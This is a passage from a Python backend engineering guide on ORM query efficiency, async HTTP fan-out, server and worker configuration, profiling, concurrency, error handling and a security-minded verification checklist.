        app.state.http = client
        yield
# GOOD: at most `limit` in flight, one total deadline; a failure cancels the rest (catch `except* httpx.HTTPError`); cap len(urls) at the caller
async def fetch_all(client: httpx.AsyncClient, urls: list[str], limit: int = 10) -> list[bytes]:
    sem = asyncio.Semaphore(limit)
    async def one(url: str) -> bytes:
        async with sem:
            resp = await client.get(url)          # configured internal URLs; user-supplied URLs go through S6
            resp.raise_for_status()
            return resp.content
    async with asyncio.timeout(30), asyncio.TaskGroup() as tg:
        tasks = [tg.create_task(one(url)) for url in urls]
    return [task.result() for task in tasks]
```

### P6 / P7 — Django ORM

```python
# BAD: 1 query for the orders, then 2 more per order; all rows loaded just to test existence
for order in Order.objects.filter(status="open"):
    print(order.customer.name, [item.sku for item in order.items.all()])
if len(Order.objects.filter(customer=customer)) > 0:
    notify(customer)
# GOOD: 2 queries in total, tenant-scoped, bounded, narrow columns
orders = (
    Order.objects.filter(tenant=tenant, status="open")
    .select_related("customer")                                              # foreign key: SQL join
    .prefetch_related(Prefetch("items", queryset=Item.objects.only("id", "order_id", "sku")))
    .order_by("-id")[:100]
)
Item.objects.bulk_create([Item(order_id=line.order_id, sku=line.sku) for line in lines], batch_size=1000)
if Order.objects.filter(tenant=tenant, customer=customer).exists():
    notify(customer)
totals = Order.objects.filter(tenant=tenant).values("status").annotate(n=Count("id"), cents=Sum("total_cents"))
for order in Order.objects.filter(tenant=tenant).iterator(chunk_size=2000):   # exports: constant memory
    write_row(order)
```

- `bulk_create`, `bulk_update(objs, ["status"], batch_size=1000)` and `update()` skip `save()` and signals. Prove the query count with `with self.assertNumQueries(2):` and django-debug-toolbar in development. Django 6.1: `Order.objects.fetch_mode(models.FETCH_RAISE)` makes an unplanned lazy load raise `FieldFetchBlocked`.
- Connections: under WSGI set `CONN_MAX_AGE = 60` and `CONN_HEALTH_CHECKS = True`. Under ASGI keep `CONN_MAX_AGE = 0` and use the psycopg pool: `"OPTIONS": {"pool": {"min_size": 2, "max_size": 10, "timeout": 5}}` (needs `psycopg[pool]`).

### P6 / P7 — SQLAlchemy 2

```python
# BAD: one lazy load per row; with AsyncSession the same access raises MissingGreenlet
for order in session.scalars(select(Order)):
    print(order.customer.name, len(order.items))
# GOOD: loading declared per query; raiseload("*") turns a forgotten relation into an error
stmt = (
    select(Order).where(Order.tenant_id == tenant_id)
    .options(joinedload(Order.customer), selectinload(Order.items), raiseload("*"))
    .order_by(Order.id.desc()).limit(100)
)
orders = session.scalars(stmt).all()
session.execute(insert(Item), [{"order_id": 1, "sku": "A"}, {"order_id": 1, "sku": "B"}])   # one executemany
for batch in session.scalars(select(Event).execution_options(yield_per=1000)).partitions():   # streamed in batches
    handle(batch)
engine = create_engine(DB_URL, pool_size=10, max_overflow=5, pool_timeout=5, pool_pre_ping=True, pool_recycle=1800)
SessionLocal = async_sessionmaker(create_async_engine(ASYNC_DB_URL, pool_size=10, max_overflow=5), expire_on_commit=False)
```

- Create the engine once per process. `workers × (pool_size + max_overflow)` must stay below the database's connection limit. Alembic owns schema changes: `alembic revision --autogenerate -m "..."`, review the file, `alembic upgrade head`.
- `AsyncSession`: one per request or task, never shared by concurrent tasks (no `asyncio.gather` on one session); load relations eagerly or with `await session.refresh(obj, ["items"])`; stream with `await session.stream_scalars(stmt)`. `yield_per` also switches on server-side cursors (`stream_results`).

### P13 / P14 — Servers, workers, jobs, serialization

| Need | Use |
|---|---|
| ASGI app (FastAPI, Starlette, Litestar, Django ASGI) | `uvicorn app.main:app --workers 4` (`uvicorn[standard]` adds uvloop and httptools) · `gunicorn -k uvicorn_worker.UvicornWorker` (package `uvicorn-worker`; `uvicorn.workers` is deprecated) · Gunicorn 27's own `-k asgi` worker · `granian --interface asgi app.main:app` (Granian 2.8) · Hypercorn 0.18 for HTTP/2 (last release 2025-11) |
| WSGI app (Django, Flask) | `gunicorn -w 5 -k gthread --threads 4 config.wsgi:application` |
| Worker count and recycling | Async: one worker per CPU core. Sync: Gunicorn's starting point `2 × cores + 1`. Every worker has its own pool and caches. Gunicorn `--max-requests 1000 --max-requests-jitter 100`; uvicorn `--limit-max-requests 1000` |
| Background jobs | Celery 5.7 · Dramatiq 2.2 · RQ 3.1 · Temporal (`temporalio`) for long workflows · Django Tasks (`django.tasks`, 6.0+; the default `ImmediateBackend` runs inline, so configure a real backend). ARQ is in maintenance-only mode; taskiq is pre-1.0 |
| A Celery task | `@app.task(bind=True, acks_late=True, retry_on_worker_lost=True, autoretry_for=(httpx.TransportError,), retry_backoff=True, retry_jitter=True, max_retries=5, soft_time_limit=50, time_limit=60)`. Pass ids, not objects. `acks_late` alone redelivers when the whole worker dies; a killed pool child (out of memory) is acknowledged and lost without `retry_on_worker_lost` (5.7+) or `reject_on_worker_lost` (older, no retry cap). Both can run a task twice, so it must be idempotent. On Redis the `visibility_timeout` (1 h) must exceed the longest task. Keep the JSON serializer (the default); `worker_prefetch_multiplier = 1` for long tasks |
| Serialization | `Model.model_validate_json(raw)` (one pass) instead of `json.loads` + `model_validate`; `ITEMS = TypeAdapter(list[Item])` at module level, then `ITEMS.validate_json(raw)`; `orjson.dumps(obj)` (returns `bytes`) for hot `json.dumps` calls; `msgspec.json.Decoder(Item).decode(raw)`; in FastAPI return the object and let `response_model` serialize it once |

### P1 — Profile and benchmark

```bash
py-spy record -o profile.svg --pid 12345               # flame graph of a running process, no restart
py-spy top --pid 12345                                 # live hot functions; `py-spy dump --pid 12345` shows where it is stuck
python -m profiling.sampling attach -a --flamegraph -d 30 -o profile.html 12345   # Python 3.15+, built in; -a = all threads
python -m cProfile -o out.prof -m app.cli && snakeviz out.prof                 # exact call counts, with a viewer
scalene run app.py && scalene view --cli               # CPU and memory per line (Scalene 2 commands)
memray run -o mem.bin app.py && memray flamegraph mem.bin                      # allocations; Linux and macOS
python -X tracemalloc=25 app.py                        # then tracemalloc.take_snapshot().statistics("lineno")
pytest --benchmark-only --benchmark-autosave           # later: pytest --benchmark-only --benchmark-compare
python -m pyperf timeit -s "from app.text import slug" "slug('Hello World')" -o new.json && python -m pyperf compare_to old.json new.json
```

## Concurrency model

- **GIL build (default):** one thread executes Python bytecode at a time, so threads speed up waiting, not computing. **Free-threaded build:** threads run in parallel. On both, compound steps (`counter[key] += 1`, check-then-insert) race: guard them with `threading.Lock`.
- **asyncio:** tasks switch only at `await`. Code between two awaits is atomic with respect to other tasks; a check, an `await`, then a write on shared state is a race. Django async views: use the `a`-prefixed ORM methods (`aget`, `acount`, `async for`) or `sync_to_async`; a sync ORM call on the event loop raises `SynchronousOnlyOperation`.
- **Tasks and state:** the loop holds tasks weakly: use `asyncio.TaskGroup`, or store the result of `asyncio.create_task` (Ruff `RUF006`). `asyncio.CancelledError` is a `BaseException`: clean up in `finally` or `async with` and let it propagate. Per-request state lives in `contextvars.ContextVar`, never in module globals. Never share a database connection or SQLAlchemy `Session` between threads or tasks.
- **Classic deadlocks:** calling `asyncio.run` or `loop.run_until_complete` from code already on the loop; a pool task waiting on another task queued in the same full pool; holding one pooled connection while awaiting a second from the same pool; forking a process that has running threads.

## Errors and resources

- Own every resource with `with` / `async with`: files, locks, sessions, clients, transactions, `tempfile.TemporaryDirectory()`; `contextlib.ExitStack` for a variable number of them. Django: catch database errors outside the `with transaction.atomic():` block, never inside it. SQLAlchemy: `with session.begin():` commits or rolls back for you.
- Catch the narrowest exception you can handle. `except Exception` belongs only at the boundary (request handler, task, CLI entry) and must call `logger.exception(...)`. Never write bare `except:`; it also catches `KeyboardInterrupt` and task cancellation.
- Chain with `raise OrderError("payment failed") from exc`. Never `return` inside `finally`: it discards the exception in flight (a `SyntaxWarning` since 3.14). Check what does not raise by itself: `resp.raise_for_status()`, `subprocess.run(..., check=True)`, `cursor.rowcount` after a conditional `UPDATE`.
- Translate domain errors to HTTP in one place: FastAPI `@app.exception_handler(DomainError)`, DRF `EXCEPTION_HANDLER`, Django middleware. Anything unknown becomes a 500 with a generic body and a request id (S16).

## Frameworks and architecture fit

| Style or need | Use | Pick when / note |
|---|---|---|
| Full-stack MVC (Django calls it MVT) | Django 6.1, with Django REST Framework 3.18 or Django Ninja 1.8 for APIs | CRUD-heavy product: ORM, migrations, auth, admin, CSRF and forms are built in |
| Minimal / micro | Flask 3.1 (sync), Quart 0.23 (async, Flask API), Starlette 1.11, aiohttp 3.14 | A small service where you choose every component yourself |
| Structured, typed, dependency injection | FastAPI 0.168, Litestar 2.25 | JSON APIs with OpenAPI, async I/O, layered or Clean layouts |
| High-performance parts | Granian or uvicorn + uvloop, msgspec, orjson, asyncpg | Only for a hot path measured under P1 |
| Database | Django ORM · SQLAlchemy 2.1 + Alembic 1.20 · SQLModel (pre-1.0) | Drivers: psycopg 3.3 (sync and async), asyncpg 0.32, mysqlclient, PyMySQL |
| Validation | pydantic 2.14 · msgspec 0.23 · attrs 26 | Validate at the boundary, pass typed objects inward |
| Auth | The framework's own (Django auth, DRF permissions, FastAPI `Security` dependencies) · Authlib 1.10 for OAuth / OIDC · PyJWT 2.15 or joserfc 1.8 for JWT | Never hand-roll sessions or token checks |
| HTTP client | httpx2 2.18 (sync and async; same API as httpx) · httpx 0.29 where the project already has it · aiohttp · requests 2.34 (sync) | One shared client with timeouts (P8, P11). Do not mix httpx and httpx2 objects: their classes differ |
| Testing | pytest · hypothesis · pytest-django · `httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test")` or `fastapi.testclient.TestClient` · testcontainers 4.15 | testcontainers gives tests a real PostgreSQL or Redis. `TestClient` needs `httpx2` installed (plain `httpx` is deprecated there) |
| Switch on, watch out | Django, DRF, Flask: section "S8 / S15 / S19" above; FastAPI: section "S2 / S7 / S8 / S12" | Off by default: DRF permissions and pagination, Flask CSRF and cookie flags, FastAPI authentication and body limits |
| Boundaries | import-linter 2.18: `lint-imports` | In `pyproject.toml`: `[tool.importlinter]` `root_package = "app"`, then `[[tool.importlinter.contracts]]` with `name`, `type = "layers"`, `layers = ["app.api", "app.services", "app.domain"]` (a layer may import only layers listed after it) |

```text
project/                      Django: one app per module, thin views
  config/                     settings/, urls.py, asgi.py, wsgi.py
  orders/
    models.py                 tables and invariants
    selectors.py              read queries: tenant-scoped, select_related / prefetch_related
    services.py               writes and use cases, each in transaction.atomic()
    api.py  tasks.py  tests/  views / serializers / Ninja routers validate, authorize, call a service; jobs call services

src/app/                      FastAPI: Clean / layered, dependencies point inward
  main.py                     app factory, lifespan, middleware, exception handlers
  api/  schemas/              routers and dependencies (auth, session); pydantic request and response models
  services/                   use cases; no FastAPI or SQLAlchemy imports
  domain/                     entities, rules and repository Protocols; imports nothing from the other folders
  repositories/               SQLAlchemy implementations of those Protocols, injected through api/ dependencies
  infrastructure/             engine, HTTP clients, cache, queue
```

## Verify

```bash
uv sync --locked                                   # fails when uv.lock and pyproject.toml disagree
uv run ruff format --check . && uv run ruff check .
uv run mypy .                                      # or the project's checker: pyright · ty check · pyrefly check
uv run pytest -q --cov                             # --cov needs pytest-cov
uv export --format requirements.txt --no-emit-project -o requirements.lock.txt && uvx pip-audit -r requirements.lock.txt --require-hashes --disable-pip
uv run ruff check --select S --per-file-ignores '**/tests/**:S101' . && uv run lint-imports   # security lint (or: bandit -r src -ll); layer contracts
python manage.py check --deploy --fail-level WARNING && python manage.py makemigrations --check --dry-run   # Django, with the production settings module
```

- A pass is exit code 0 from every command: Ruff prints `All checks passed!`, pytest ends with `N passed` and no failures, pip-audit prints `No known vulnerabilities found`. Other managers: `poetry check --lock && poetry sync` · `pdm lock --check && pdm sync` · `python -m pip install --require-hashes -r requirements.txt` then `pip-audit`. Benchmarks and profiles: the commands under P1 above.
- A new dependency: confirm the name with `pip index versions NAME`, add it with `uv add NAME`, commit `uv.lock`. Declare a private index as `[[tool.uv.index]]` with `explicit = true` and bind packages to it in `[tool.uv.sources]`; uv stops at the first index that has a package, pip with `--extra-index-url` does not.

## Checklist

1. Every SQL statement passes values through the driver's placeholders; table, column and sort names come from a dict of constants. No `shell=True`, `os.system`, `eval`, `exec`, `pickle.loads`, `yaml.load` or `torch.load(weights_only=False)` touches external data (S1, S4).
2. Every request body passes a pydantic model, form or serializer with `extra="forbid"` or listed `fields`; there is no `"__all__"` and no `Model(**request.data)` (S2, S8).
3. Every route has an authentication dependency or permission class, and every query is filtered by the caller's user or tenant (S7, S8).
4. Paths are resolved and checked with `is_relative_to`; archives are extracted with `filter="data"` after a count and size check (S5).
5. Every outbound call has an explicit timeout; user-supplied URLs go through the resolve, check, pin fetch; `verify=False` appears nowhere (S6, S10, P11).
6. Passwords use argon2-cffi or Django's hashers, tokens come from `secrets`, secrets are compared with `hmac.compare_digest`, and no `assert` guards anything (S9, S10).
7. Jinja2 runs with autoescape; no user text is used as a template or a format string; `mark_safe` and the `safe` filter never receive user data (S3).
8. No blocking call sits inside `async def`; fan-out is bounded by a semaphore; one HTTP client and one engine exist per process (P8, P9).
9. No query runs inside a loop; `assertNumQueries`, `FETCH_RAISE` or `raiseload("*")` proves the count in a test (P6, P16).
10. Nothing is unbounded: slicing or `.limit()` on list queries, pagination on every list endpoint, `.iterator()` / `yield_per` / chunks for exports, `maxsize` on every cache (P5, P7, P12, S13).
11. The lockfile is committed and enforced (`uv sync --locked` or `--require-hashes`), the audit is clean, `manage.py check --deploy` passes, `DEBUG` is off (S17, S19).
